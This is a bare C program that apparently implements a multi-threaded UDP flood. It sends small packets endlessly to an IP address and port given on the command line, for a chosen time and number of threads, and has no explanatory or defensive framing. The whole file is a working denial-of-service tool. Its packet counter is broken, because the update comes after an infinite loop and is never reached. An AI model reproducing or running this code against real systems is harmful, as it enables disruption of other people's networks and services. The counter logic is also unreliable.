#define _GNU_SOURCE
#include <arpa/inet.h>
#include <pthread.h>
#include <netinet/in.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <unistd.h>

typedef struct{
    uint32_t ip;
    uint16_t port;
    volatile uint64_t *ctr;
}T;

static void*blast(void*p){
    T*a=p;
    int s=socket(AF_INET,SOCK_DGRAM,0);
    int b=1<<22;
    setsockopt(s,SOL_SOCKET,SO_SNDBUF,&b,sizeof(b));
    struct sockaddr_in d={.sin_family=AF_INET,.sin_port=htons(a->port),.sin_addr={a->ip}};
    char buf[28];
    memset(buf,0x42,sizeof(buf));
    uint64_t c=0;
    while(1){
        for(int i=0;i<32;++i)sendto(s,buf,sizeof(buf),0,(struct sockaddr*)&d,sizeof(d));
        c+=32;
    }
    __atomic_fetch_add(a->ctr,c,__ATOMIC_RELAXED);
    return 0;
}

int main(int c,char**v){
    if(c!=5){printf("usage: %s ip port sec threads\n",v[0]);return 1;}
    uint32_t ip;inet_pton(AF_INET,v[1],&ip);
    uint16_t port=atoi(v[2]);
    int sec=atoi(v[3]);
    int thr=atoi(v[4]);
    volatile uint64_t cnt=0;
    pthread_t*t=malloc(thr*sizeof(pthread_t));
    for(int i=0;i<thr;++i)pthread_create(&t[i],0,blast,&(T){ip,port,&cnt});
    sleep(sec);
    printf("%lu\n",cnt);
    return 0;
}
